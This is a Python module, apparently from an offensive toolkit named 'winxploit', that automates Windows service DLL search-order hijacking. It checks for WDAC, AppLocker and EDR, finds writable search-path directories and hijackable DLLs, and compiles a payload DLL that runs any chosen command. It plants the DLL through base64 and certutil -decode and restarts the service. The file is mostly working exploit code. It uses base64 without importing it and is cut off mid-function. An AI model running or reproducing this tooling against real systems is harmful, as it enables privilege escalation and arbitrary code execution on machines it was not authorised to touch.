"""
winxploit.modules.escalation.service.dll_hijack - Service DLL Hijacking
=======================================================================

Exploits the Windows DLL search order for services to load a malicious
DLL instead of (or in addition to) the legitimate one.  When a service
binary loads a DLL that does not exist in a higher-priority search path,
an attacker who can write to one of the earlier directories in the search
order can plant a DLL that executes arbitrary code.

The module also supports the *proxy DLL* pattern: the malicious DLL
forwards all exports to the legitimate DLL while executing a payload in
``DllMain``.

MITRE ATT&CK: T1574.001 (Hijack Execution Flow: DLL Search Order Hijacking)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
import struct
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.defense_check import (
    check_edr_presence,
    check_wdac_status,
)
from winxploit.utils.locale import parse_reg_query

# Payload factory integration: generate a proper DLL payload with command
# execution in DllMain, compiled via MinGW when available.
from winxploit.payload.templates.dll_template import (
    compile_dll,
    generate_dll_source,
)

# Standard Windows DLL search order (SafeDllSearchMode enabled).
_DEFAULT_DLL_SEARCH_ORDER = [
    # 1. Directory from which the application loaded
    "{app_dir}",
    # 2. System directory (C:\Windows\System32)
    "C:\\Windows\\System32",
    # 3. 16-bit system directory
    "C:\\Windows\\System",
    # 4. Windows directory
    "C:\\Windows",
    # 5. Current directory
    ".",
    # 6. PATH directories (expanded at runtime)
]

# Well-known DLLs that are commonly missing or hijackable in third-party services.
_COMMON_HIJACKABLE_DLLS = [
    "VERSION.dll",
    "USERENV.dll",
    "DBGHELP.dll",
    "CRYPTSP.dll",
    "dwmapi.dll",
    "profapi.dll",
    "wer.dll",
    "uxtheme.dll",
    "PROPSYS.dll",
    "secur32.dll",
    "netapi32.dll",
    "cscapi.dll",
    "LINKINFO.dll",
    "ntshrui.dll",
    "srvcli.dll",
]


def _build_minimal_pe_dll() -> bytes:
    """Build a minimal valid PE DLL stub (x64).

    Returns a byte string containing a minimal PE/COFF DLL that has a
    valid ``DllMain`` entry point which simply returns ``TRUE``.  This
    stub does NOT contain a payload -- it serves as a structural
    placeholder that Windows will load without crashing the host process.

    In a real engagement, replace this with a compiled proxy DLL or
    payload DLL.  See the ``DLL_PATH`` and ``PROXY_ORIGINAL`` options.
    """
    # DOS header
    dos_header = bytearray(64)
    dos_header[0:2] = b"MZ"
    struct.pack_into("<I", dos_header, 60, 64)  # e_lfanew -> PE header at 0x40

    # PE signature
    pe_sig = b"PE\x00\x00"

    # COFF header (x64)
    coff_header = struct.pack(
        "<HHIIIHH",
        0x8664,  # Machine: AMD64
        1,       # NumberOfSections
        0,       # TimeDateStamp
        0,       # PointerToSymbolTable
        0,       # NumberOfSymbols
        0xF0,    # SizeOfOptionalHeader
        0x2022,  # Characteristics: DLL | EXECUTABLE_IMAGE | LARGE_ADDRESS_AWARE
    )

    # Optional header (PE32+)
    opt_header = bytearray(0xF0)
    struct.pack_into("<H", opt_header, 0, 0x020B)   # Magic: PE32+
    struct.pack_into("<I", opt_header, 16, 0x1000)   # AddressOfEntryPoint
    struct.pack_into("<Q", opt_header, 24, 0x10000)  # ImageBase
    struct.pack_into("<I", opt_header, 32, 0x1000)   # SectionAlignment
    struct.pack_into("<I", opt_header, 36, 0x200)    # FileAlignment
    struct.pack_into("<H", opt_header, 40, 6)        # MajorOSVersion
    struct.pack_into("<H", opt_header, 44, 6)        # MajorSubsystemVersion
    struct.pack_into("<I", opt_header, 56, 0x3000)   # SizeOfImage
    struct.pack_into("<I", opt_header, 60, 0x200)    # SizeOfHeaders
    struct.pack_into("<H", opt_header, 68, 3)        # Subsystem: CONSOLE
    struct.pack_into("<H", opt_header, 70, 0x8160)   # DllCharacteristics: NX | DYNAMIC_BASE | HIGH_ENTROPY_VA | TERMINAL_SERVER_AWARE
    struct.pack_into("<Q", opt_header, 72, 0x100000)  # SizeOfStackReserve
    struct.pack_into("<Q", opt_header, 80, 0x1000)    # SizeOfStackCommit
    struct.pack_into("<Q", opt_header, 88, 0x100000)  # SizeOfHeapReserve
    struct.pack_into("<Q", opt_header, 96, 0x1000)    # SizeOfHeapCommit
    struct.pack_into("<I", opt_header, 108, 16)       # NumberOfRvaAndSizes

    # Section header (.text)
    section = bytearray(40)
    section[0:6] = b".text\x00"
    struct.pack_into("<I", section, 8, 0x1000)    # VirtualSize
    struct.pack_into("<I", section, 12, 0x1000)   # VirtualAddress
    struct.pack_into("<I", section, 16, 0x200)    # SizeOfRawData
    struct.pack_into("<I", section, 20, 0x200)    # PointerToRawData
    struct.pack_into("<I", section, 36, 0x60000020)  # Characteristics: CODE | EXECUTE | READ

    # Build headers (pad to 0x200)
    headers = bytes(dos_header) + pe_sig + coff_header + bytes(opt_header) + bytes(section)
    headers = headers.ljust(0x200, b"\x00")

    # .text section: DllMain that returns TRUE
    # mov eax, 1 / ret
    code = b"\xB8\x01\x00\x00\x00\xC3"
    text_section = code.ljust(0x200, b"\x00")

    # Pad to SizeOfImage
    pe_data = headers + text_section
    pe_data = pe_data.ljust(0x3000, b"\x00")

    return pe_data


class ServiceDLLHijack(BaseModule):
    """Hijack a service's DLL search order to execute a malicious DLL under
    the service account.

    The attack flow:
    1. Run pre-flight defense checks (WDAC, AppLocker DLL rules, EDR).
    2. Identify the service binary and its installation directory.
    3. Determine the DLL search order for the service.
    4. Probe for writable directories in the search path using ``icacls``
       (including subdirectories under C:\\Windows that may be writable,
       e.g. C:\\Windows\\Temp, C:\\Windows\\Tasks).
    5. Identify known-hijackable DLLs via registry queries (both KnownDLLs
       and KnownDLLs32 for WoW64) and ``tasklist /m`` for runtime DLL
       dependencies.
    6. Plant the malicious DLL (or a proxy DLL) in the highest-priority
       writable directory.
    7. Restart the service to trigger DLL loading.
    8. Cleanup removes the planted DLL.

    Proxy DLL support:
        When ``PROXY_ORIGINAL`` is set, the module documents that the planted
        DLL should forward exports to the original.  Set ``DLL_PATH`` to a
        pre-compiled proxy DLL for production use.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/service/dll_hijack"
    description = (
        "Hijack a service's DLL search order by planting a malicious DLL "
        "in a writable directory that precedes the legitimate DLL location"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1574/001/",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation/dll-hijacking",
        "https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order",
    ]
    mitre_attack = ["T1574.001"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "DLL file planted in a writable directory",
        "Service restart (EventID 7036)",
        "Process creation (icacls, sc, reg, tasklist)",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True
    evasion_chain: list[str] = []

    # -- Internal state -----------------------------------------------------

    _planted_dll_path: str = ""
    _target_service: str = ""

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session identifier to operate on",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="SERVICE_NAME",
            description="Target service name (leave empty with AUTO_SELECT=true)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="DLL_NAME",
            description=(
                "Name of the DLL to hijack (e.g. 'VERSION.dll'); "
                "auto-detected if empty"
            ),
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="TARGET_DIR",
            description=(
                "Writable directory to plant the DLL in; auto-detected if empty"
            ),
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="AUTO_SELECT",
            description="Automatically discover and select a vulnerable service",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="DLL_PATH",
            description=(
                "Path to a pre-compiled DLL payload to plant instead of "
                "the generated stub.  For production use, supply a proxy "
                "DLL that forwards exports to the original.  If empty, a "
                "minimal PE DLL stub is generated (loads but has no payload)."
            ),
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="PROXY_ORIGINAL",
            description=(
                "Path to the original DLL that the proxy should forward "
                "exports to.  When set, the module documents the proxy DLL "
                "template configuration.  Only meaningful when DLL_PATH "
                "points to a proxy DLL."
            ),
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="GENERATE_DLL",
            description=(
                "Generate a proper payload DLL using the payload factory "
                "and MinGW cross-compiler instead of the minimal PE stub.  "
                "The generated DLL executes COMMAND via WinExec on load.  "
                "Falls back to the minimal stub if MinGW is unavailable."
            ),
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="COMMAND",
            description=(
                "Command to execute when the DLL is loaded (used when "
                "GENERATE_DLL is True and DLL_PATH is not set)"
            ),
            option_type=OptionType.STRING,
            required=False,
            default="cmd.exe /c whoami > C:\\Windows\\Temp\\dll_hijack.txt",
        )

    # ======================================================================
    # Pre-flight defense checks
    # ======================================================================

    async def pre_flight_checks(self, session: Any) -> list[str]:
        """Check for WDAC, AppLocker DLL rules, and EDR that monitor DLL loads."""
        warnings: list[str] = []

        # Check WDAC (blocks unsigned DLLs)
        try:
            wdac_enforced = await check_wdac_status(session)
            if wdac_enforced:
                warnings.append(
                    "WDAC (Windows Defender Application Control) is ENFORCING. "
                    "Unsigned DLLs will be blocked from loading.  The planted "
                    "DLL must be signed or WDAC must be bypassed."
                )
        except Exception:
            pass

        # Check AppLocker DLL rules
        try:
            stdout, _, rc = await self._exec(
                session,
                "reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\SrpV2\\Dll /s 2>nul",
            )
            if rc == 0 and "REG_SZ" in stdout:
                warnings.append(
                    "AppLocker DLL rules are configured.  The planted DLL "
                    "may be blocked by AppLocker policy."
                )
        except Exception:
            pass

        # Check EDR presence
        try:
            edr_products = await check_edr_presence(session)
            if edr_products:
                warnings.append(
                    f"EDR/AV detected: {', '.join(edr_products)}.  "
                    f"DLL planting and service restarts may trigger alerts."
                )
        except Exception:
            pass

        return warnings

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Non-destructive probe: find services vulnerable to DLL hijacking."""
        try:
            # Run pre-flight defense checks
            defense_warnings = await self.pre_flight_checks(session)

            service_name = self.get_option("SERVICE_NAME")
            dll_name = self.get_option("DLL_NAME")
            target_dir = self.get_option("TARGET_DIR")

            if service_name:
                opportunities = await self._analyze_service_dll_hijack(
                    session, service_name, dll_name, target_dir
                )
                if opportunities:
                    details_parts = [
                        f"{o['dll_name']} -> {o['plant_path']}"
                        for o in opportunities[:3]
                    ]
                    defense_note = ""
                    if defense_warnings:
                        defense_note = (
                            f"  Defense warnings: {'; '.join(defense_warnings)}"
                        )
                    return CheckResult.likely_vulnerable(
                        confidence=0.85,
                        details=(
                            f"Service '{service_name}' is vulnerable to DLL hijacking: "
                            f"{'; '.join(details_parts)}{defense_note}"
                        ),
                    )
                return CheckResult.not_vulnerable(
                    details=f"No DLL hijacking opportunities found for '{service_name}'"
                )

            # Auto-discover
            vulnerable = await self._find_vulnerable_services(session)
            if vulnerable:
                summaries = [
                    f"{v['service_name']}: {v['dll_name']} -> {v['plant_path']}"
                    for v in vulnerable[:5]
                ]
                defense_note = ""
                if defense_warnings:
                    defense_note = (
                        f"  Defense warnings: {'; '.join(defense_warnings)}"
                    )
                return CheckResult.likely_vulnerable(
                    confidence=0.8,
                    details=(
                        f"Found {len(vulnerable)} DLL hijacking opportunity(ies): "
                        f"{'; '.join(summaries)}{defense_note}"
                    ),
                )
            return CheckResult.not_vulnerable(
                details="No DLL hijacking opportunities found"
            )
        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute the DLL hijacking attack."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        try:
            # Run pre-flight defense checks
            output_lines.append("[*] Running pre-flight defense checks...")
            defense_warnings = await self.pre_flight_checks(session)
            for warning in defense_warnings:
                output_lines.append(f"[!] WARNING: {warning}")
            if not defense_warnings:
                output_lines.append("[+] No blocking defenses detected")
            output_lines.append("")

            service_name = self.get_option("SERVICE_NAME")
            dll_name = self.get_option("DLL_NAME")
            target_dir = self.get_option("TARGET_DIR")
            auto_select = self.get_option("AUTO_SELECT")
            custom_dll_path = self.get_option("DLL_PATH")
            proxy_original = self.get_option("PROXY_ORIGINAL")

            # -- Resolve target --------------------------------------------------
            target: dict[str, Any] | None = None

            if service_name:
                opportunities = await self._analyze_service_dll_hijack(
                    session, service_name, dll_name, target_dir
                )
                if opportunities:
                    target = opportunities[0]
                    target["service_name"] = service_name

            elif auto_select:
                output_lines.append("[*] Auto-selecting vulnerable service...")
                vulnerable = await self._find_vulnerable_services(session)
                if vulnerable:
                    target = vulnerable[0]
                    service_name = target["service_name"]
                    output_lines.append(
                        f"[+] Selected: {service_name} "
                        f"({target['dll_name']} -> {target['plant_path']})"
                    )

            if not target:
                return ModuleResult.failure(
                    error="No DLL hijacking opportunity found",
                    output="\n".join(output_lines),
                )

            if not service_name:
                service_name = target.get("service_name", "")
            self._target_service = service_name

            plant_path = target["plant_path"]
            hijack_dll = target["dll_name"]
            self._planted_dll_path = plant_path

            output_lines.append(f"[*] Service: {service_name}")
            output_lines.append(f"[*] DLL to hijack: {hijack_dll}")
            output_lines.append(f"[*] Plant location: {plant_path}")
            output_lines.append(
                f"[*] Writable directory: {target.get('writable_dir', 'N/A')}"
            )

            # -- Proxy DLL documentation -----------------------------------------
            if proxy_original:
                output_lines.append("")
                output_lines.append("[*] Proxy DLL configuration:")
                output_lines.append(
                    f"    Original DLL to forward exports to: {proxy_original}"
                )
                output_lines.append(
                    "    The planted DLL should use export forwarding or "
                    "DLL_PROCESS_ATTACH hooking to load and forward calls "
                    "to the original DLL while executing the payload."
                )
                output_lines.append(
                    "    Template: Use SharpDLLProxy, DueDLLigence, or a "
                    "custom proxy DLL generator to build the forwarding DLL."
                )
                output_lines.append("")

            # -- Plant the DLL ---------------------------------------------------
            output_lines.append(f"[*] Planting DLL at: {plant_path}")

            generate_dll_opt = self.get_option("GENERATE_DLL")
            dll_command = self.get_option("COMMAND") or ""
            factory_dll_ok = False  # Tracks if payload factory DLL was deployed

            if custom_dll_path:
                # User provided a pre-compiled DLL -- copy it to the plant location
                output_lines.append(
                    f"[*] Using custom DLL from: {custom_dll_path}"
                )
                copy_cmd = f'copy /y "{custom_dll_path}" "{plant_path}"'
                cp_result = await self._exec(session, copy_cmd)
                if cp_result[2] != 0:
                    return ModuleResult.failure(
                        error=(
                            f"Failed to copy DLL to {plant_path}: "
                            f"{cp_result[1] or cp_result[0]}"
                        ),
                        output="\n".join(output_lines),
                    )
                output_lines.append("[+] Custom DLL planted successfully")
            elif generate_dll_opt and dll_command:
                # Attempt to generate a proper DLL with payload via the
                # payload factory (requires MinGW cross-compiler).
                import shutil
                import tempfile
                from pathlib import Path as _Path

                mingw_available = shutil.which("x86_64-w64-mingw32-gcc") is not None
                factory_dll_ok = False

                if mingw_available:
                    output_lines.append(
                        "[*] GENERATE_DLL=True and MinGW detected; "
                        "compiling payload DLL ..."
                    )
                    output_lines.append(f"[*] DLL payload command: {dll_command}")

                    try:
                        dll_src = generate_dll_source(dll_command)
                        with tempfile.NamedTemporaryFile(
                            suffix=".dll", delete=False
                        ) as tmp:
                            tmp_dll = _Path(tmp.name)
                        compiled = compile_dll(dll_src, tmp_dll, arch="x64")
                        if compiled is not None and compiled.exists():
                            dll_bytes = compiled.read_bytes()
                            compiled.unlink(missing_ok=True)
                            b64_data = base64.b64encode(dll_bytes).decode("ascii")
                            temp_b64 = f"{plant_path}.b64"
                            await self._exec(
                                session,
                                f'cmd.exe /c "echo {b64_data} > "{temp_b64}""',
                            )
                            dec_result = await self._exec(
                                session,
                                f'certutil -decode "{temp_b64}" "{plant_path}" >nul 2>&1',
                            )
                            await self._exec(
                                session,
                                f'del /f /q "{temp_b64}" 2>nul',
                            )
                            if dec_result[2] == 0:
                                output_lines.append(
                                    "[+] Compiled payload DLL planted successfully"
                                )
                                factory_dll_ok = True
                            else:
                                output_lines.append(
                                    "[!] certutil decode failed; "
                                    "falling back to minimal PE stub"
                                )
                        else:
                            tmp_dll.unlink(missing_ok=True)
                            output_lines.append(
                                "[!] DLL compilation failed; "
                                "falling back to minimal PE stub"
                            )
                    except Exception as exc:
                        output_lines.append(
                            f"[!] DLL generation error: {exc}; "
                            "falling back to minimal PE stub"
                        )
                else:
                    output_lines.append(
                        "[*] GENERATE_DLL=True but MinGW not available "
                        "(install x86_64-w64-mingw32-gcc); "
                        "falling back to minimal PE stub"
                    )

                if factory_dll_ok:
                    pass  # DLL already planted; skip stub generation
            else:
                # No custom DLL and no factory DLL requested
                output_lines.append(
                    "[*] No custom DLL provided (DLL_PATH not set)."
                )

            # Generate and plant the minimal PE DLL stub when needed
            # (factory DLL compilation unavailable or not requested)
            if not custom_dll_path and not (
                generate_dll_opt and dll_command and factory_dll_ok
            ):
                output_lines.append(
                    "[*] Generating minimal PE DLL stub (valid PE, no payload)."
                )
                output_lines.append(
                    "[!] NOTE: For a real engagement, set DLL_PATH to a "
                    "compiled payload DLL or proxy DLL.  The stub is only "
                    "useful for confirming the hijack vector (the service "
                    "will load it without crashing)."
                )

                # Write the minimal PE DLL via certutil decode
                pe_bytes = _build_minimal_pe_dll()
                b64_data = base64.b64encode(pe_bytes).decode("ascii")

                # Write base64 to temp file, then decode to target
                temp_b64 = f"{plant_path}.b64"
                write_cmd = (
                    f'cmd.exe /c "echo {b64_data} > "{temp_b64}""'
                )
                wr_result = await self._exec(session, write_cmd)
                if wr_result[2] != 0:
                    return ModuleResult.failure(
                        error=(
                            f"Failed to write DLL stub at {plant_path}: "
                            f"{wr_result[1] or wr_result[0]}"
                        ),
                        output="\n".join(output_lines),
                    )

                decode_cmd = (
                    f'certutil -decode "{temp_b64}" "{plant_path}" >nul 2>&1'
                )
                dec_result = await self._exec(session, decode_cmd)
                # Clean up temp b64 file
                await self._exec(session, f'del /f /q "{temp_b64}" 2>nul')

                if dec_result[2] != 0:
                    # Fallback: write a marker file (still creates the file
                    # to confirm writability, but it will NOT load as a DLL)
                    output_lines.append(
                        "[!] certutil decode failed; falling back to "
                        "marker file (not a valid DLL)"
                    )
                    marker_cmd = (
                        f'cmd.exe /c "echo WINXPLOIT_DLL_MARKER > "{plant_path}""'
                    )
                    mk_result = await self._exec(session, marker_cmd)
                    if mk_result[2] != 0:
                        return ModuleResult.failure(
                            error=(
                                f"Failed to plant DLL at {plant_path}: "
                                f"{mk_result[1] or mk_result[0]}"
                            ),
                            output="\n".join(output_lines),
                        )
                else:
                    output_lines.append(
                        "[+] Minimal PE DLL stub planted successfully"
                    )

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=plant_path,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f "{plant_path}"',
                    description=(
                        f"Planted DLL '{hijack_dll}' for service "
                        f"'{service_name}' DLL hijacking"
                    ),
                )
            )

            # -- Restart the service ---------------------------------------------
            output_lines.append(f"[*] Restarting service '{service_name}'...")

            stop_result = await self._exec(session, f'sc stop "{service_name}"')
            if stop_result[2] != 0:
                output_lines.append(
                    f"[!] Stop returned code {stop_result[2]}: "
                    f"{stop_result[0].strip()}"
                )

            await self._exec(session, "ping -n 3 127.0.0.1 >nul 2>&1")

            start_result = await self._exec(session, f'sc start "{service_name}"')
            if start_result[2] != 0:
                output_lines.append(
                    f"[!] Start returned code {start_result[2]}: "
                    f"{start_result[0].strip()}"
                )
            else:
                output_lines.append("[+] Service restarted; DLL should be loaded")

            output_lines.append("[+] DLL hijacking attack complete")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"DLL hijacking failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "service_name": self._target_service,
                "planted_dll": self._planted_dll_path,
                "dll_name": target.get("dll_name", ""),
                "writable_dir": target.get("writable_dir", ""),
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1574.001"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the planted DLL."""
        if not self._planted_dll_path:
            return False

        try:
            result = await self._exec(
                session, f'del /f "{self._planted_dll_path}"'
            )
            return result[2] == 0
        except Exception:
            return False

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _get_service_binary_dir(
        self, session: Any, service_name: str
    ) -> str:
        """Get the directory containing the service binary."""
        stdout, _, rc = await self._exec(session, f'sc qc "{service_name}"')
        if rc != 0 or not stdout:
            return ""

        for line in stdout.splitlines():
            line = line.strip()
            if line.upper().startswith("BINARY_PATH_NAME"):
                raw_path = line.split(":", 1)[1].strip() if ":" in line else ""
                exe_path = self._extract_exe_path(raw_path)
                # Return the directory portion
                last_sep = exe_path.rfind("\\")
                if last_sep > 0:
                    return exe_path[:last_sep]
                return exe_path
        return ""

    async def _get_service_pid(
        self, session: Any, service_name: str
    ) -> int | None:
        """Get the PID of a running service process."""
        stdout, _, rc = await self._exec(
            session, f'sc queryex "{service_name}"'
        )
        if rc != 0 or not stdout:
            return None

        for line in stdout.splitlines():
            line = line.strip()
            if "PID" in line.upper():
                match = re.search(r":\s*(\d+)", line)
                if match:
                    pid = int(match.group(1))
                    if pid > 0:
                        return pid
        return None

    @staticmethod
    def _extract_exe_path(binary_path: str) -> str:
        """Extract the filesystem path from a service binary path string."""
        path = binary_path.strip()
        if path.startswith('"'):
            end_quote = path.find('"', 1)
            if end_quote > 0:
                return path[1:end_quote]
            return path.strip('"')

        exe_match = re.match(r"^(.*?\.\w{2,3})(?:\s|$)", path, re.IGNORECASE)
        if exe_match:
            return exe_match.group(1)
        return path

    async def _get_dll_search_dirs(
        self, session: Any, service_name: str
    ) -> list[str]:
        """Build the DLL search order for a service.

        Returns a list of directories in priority order.
        """
        dirs: list[str] = []

        # 1. Application directory
        app_dir = await self._get_service_binary_dir(session, service_name)
        if app_dir:
            dirs.append(app_dir)

        # 2-4. Standard system directories
        dirs.extend([
            "C:\\Windows\\System32",
            "C:\\Windows\\System",
            "C:\\Windows",
        ])

        # 5. PATH directories
        stdout, _, rc = await self._exec(session, "echo %PATH%")
        if rc == 0 and stdout:
            for path_entry in stdout.strip().split(";"):
                path_entry = path_entry.strip()
                if path_entry and path_entry not in dirs:
                    dirs.append(path_entry)

        return dirs

    async def _check_dir_writable(self, session: Any, directory: str) -> bool:
        """Check if a directory is writable by the current user using ``icacls``.

        Parses the ``icacls`` output to determine if any non-system principal
        has write permissions to the directory.  This correctly handles
        subdirectories under C:\\Windows that may be writable (e.g.
        C:\\Windows\\Temp, C:\\Windows\\Tasks).
        """
        stdout, _, rc = await self._exec(session, f'icacls "{directory}"')
        if rc != 0 or not stdout:
            return False

        # Get current user identity for targeted permission matching
        whoami_out, _, _ = await self._exec(session, "whoami")
        current_user = whoami_out.strip().lower()

        # Get current user's group memberships for group-based ACL matching
        groups_out, _, _ = await self._exec(session, "whoami /groups")
        user_groups: set[str] = set()
        if groups_out:
            for gline in groups_out.splitlines():
                gline = gline.strip()
                if gline and not gline.startswith("GROUP") and "===" not in gline:
                    # First token is the group SID name
                    parts = gline.split()
                    if parts:
                        user_groups.add(parts[0].lower())

        # Principals that grant write to non-admin users
        interesting_principals = {
            "everyone",
            "builtin\\users",
            "authenticated users",
            "nt authority\\authenticated users",
            current_user,
        }
        interesting_principals.update(user_groups)

        write_perms = {"(F)", "(M)", "(W)", "(WD)", "(AD)", "(WA)"}

        for line in stdout.splitlines():
            line = line.strip()
            if not line or "Successfully" in line:
                continue

            match = re.match(r"^\s*([^:]+):(.*)", line)
            if not match:
                continue

            principal = match.group(1).strip().lower()
            perm_str = match.group(2).strip()

            if any(ip in principal for ip in interesting_principals):
                if any(perm in perm_str for perm in write_perms):
                    return True

        return False

    async def _get_known_dll_list(self, session: Any) -> set[str]:
        """Query KnownDLLs and KnownDLLs32 registry keys.

        DLLs listed under these keys are always loaded from the System32
        (or SysWOW64) directory and cannot be hijacked.

        Checks both:
        - ``HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\KnownDLLs``
        - ``HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\KnownDLLs32``
          (for WoW64 processes on 64-bit Windows)
        """
        known: set[str] = set()

        # Check both KnownDLLs and KnownDLLs32
        reg_keys = [
            'HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\KnownDLLs',
            'HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\KnownDLLs32',
        ]

        for reg_key in reg_keys:
            stdout, _, rc = await self._exec(
                session,
                f'reg query "{reg_key}"',
            )
            if rc != 0 or not stdout:
                continue

            reg_values = parse_reg_query(stdout)
            for rv in reg_values:
                dll_name = rv.data.strip()
                if dll_name:
                    known.add(dll_name.lower())

        return known

    async def _get_loaded_dlls_for_service(
        self, session: Any, service_name: str
    ) -> list[str]:
        """Use ``tasklist /m`` to detect DLLs loaded by a running service.

        This finds runtime DLL dependencies that static binary path analysis
        may miss (delay-loaded DLLs, LoadLibrary calls, COM-loaded DLLs, etc.).

        Returns a list of DLL filenames loaded by the service process.
        """
        loaded_dlls: list[str] = []

        pid = await self._get_service_pid(session, service_name)
        if not pid:
            return loaded_dlls

        stdout, _, rc = await self._exec(
            session, f'tasklist /m /fi "PID eq {pid}"'
        )
        if rc != 0 or not stdout:
            return loaded_dlls

        # Parse tasklist /m output.  Format:
        # Image Name          PID Modules
        # svchost.exe         1234 ntdll.dll, kernel32.dll, ...
        for line in stdout.splitlines():
            line = line.strip()
            if not line or "===" in line or line.startswith("Image Name"):
                continue

            # Find DLL names (anything ending in .dll)
            dll_matches = re.findall(r"(\S+\.dll)", line, re.IGNORECASE)
            for dll in dll_matches:
                if dll.lower() not in {d.lower() for d in loaded_dlls}:
                    loaded_dlls.append(dll)

        return loaded_dlls

    async def _analyze_service_dll_hijack(
        self,
        session: Any,
        service_name: str,
        specific_dll: str | None = None,
        specific_dir: str | None = None,
    ) -> list[dict[str, Any]]:
        """Analyze a service for DLL hijacking opportunities.

        Returns a list of exploitation opportunities, each containing:
        - ``dll_name``: Name of the hijackable DLL
        - ``plant_path``: Full path where the DLL should be planted
        - ``writable_dir``: The writable directory
        """
        opportunities: list[dict[str, Any]] = []

        # Get known DLLs (these cannot be hijacked) -- includes KnownDLLs32
        known_dlls = await self._get_known_dll_list(session)

        # Get DLL search order
        search_dirs = await self._get_dll_search_dirs(session, service_name)
        if not search_dirs:
            return opportunities

        # Find writable directories in the search path.
        # Instead of blanket-skipping all C:\Windows subdirectories, we
        # check each one with icacls to find writable ones (e.g.
        # C:\Windows\Temp, C:\Windows\Tasks, vendor-installed subdirs).
        writable_dirs: list[str] = []
        if specific_dir:
            if await self._check_dir_writable(session, specific_dir):
                writable_dirs.append(specific_dir)
        else:
            for search_dir in search_dirs:
                if await self._check_dir_writable(session, search_dir):
                    writable_dirs.append(search_dir)

        if not writable_dirs:
            return opportunities

        # Determine candidate DLLs -- combine common hijackable DLLs with
        # DLLs actually loaded by the service process (via tasklist /m)
        candidate_dlls: list[str] = []
        if specific_dll:
            candidate_dlls = [specific_dll]
        else:
            # Start with well-known hijackable DLLs
            candidate_dlls = [
                dll for dll in _COMMON_HIJACKABLE_DLLS
                if dll.lower() not in known_dlls
            ]

            # Augment with runtime-loaded DLLs from tasklist /m
            loaded_dlls = await self._get_loaded_dlls_for_service(
                session, service_name
            )
            for dll in loaded_dlls:
                if (
                    dll.lower() not in known_dlls
                    and dll not in candidate_dlls
                ):
                    candidate_dlls.append(dll)

        # For each candidate DLL + writable directory, check if the DLL is
        # NOT already present in a higher-priority directory
        for dll_name in candidate_dlls:
            for writable_dir in writable_dirs:
                # Check if this DLL already exists in higher-priority dirs
                dll_present_higher = False
                for search_dir in search_dirs:
                    if search_dir == writable_dir:
                        break  # Reached the writable dir; no higher-priority copy
                    check_path = f"{search_dir}\\{dll_name}"
                    check_result = await self._exec(
                        session, f'if exist "{check_path}" echo FOUND'
                    )
                    if "FOUND" in check_result[0]:
                        dll_present_higher = True
                        break

                if not dll_present_higher:
                    plant_path = f"{writable_dir}\\{dll_name}"
                    opportunities.append({
                        "dll_name": dll_name,
                        "plant_path": plant_path,
                        "writable_dir": writable_dir,
                    })

        return opportunities

    async def _find_vulnerable_services(
        self, session: Any
    ) -> list[dict[str, Any]]:
        """Enumerate services and find those vulnerable to DLL hijacking.

        Returns a list of exploitation opportunities with ``service_name`` added.
        """
        vulnerable: list[dict[str, Any]] = []

        # Get non-system services
        stdout, _, rc = await self._exec(
            session,
            "wmic service get Name,PathName /format:csv",
        )
        if rc != 0 or not stdout:
            return vulnerable

        lines = stdout.strip().splitlines()
        header_idx: int | None = None
        for i, line in enumerate(lines):
            if "Name" in line and "PathName" in line:
                header_idx = i
                break

        if header_idx is None:
            return vulnerable

        headers = [h.strip() for h in lines[header_idx].split(",")]

        service_list: list[tuple[str, str]] = []
        for line in lines[header_idx + 1:]:
            line = line.strip()
            if not line:
                continue

            fields = line.split(",")
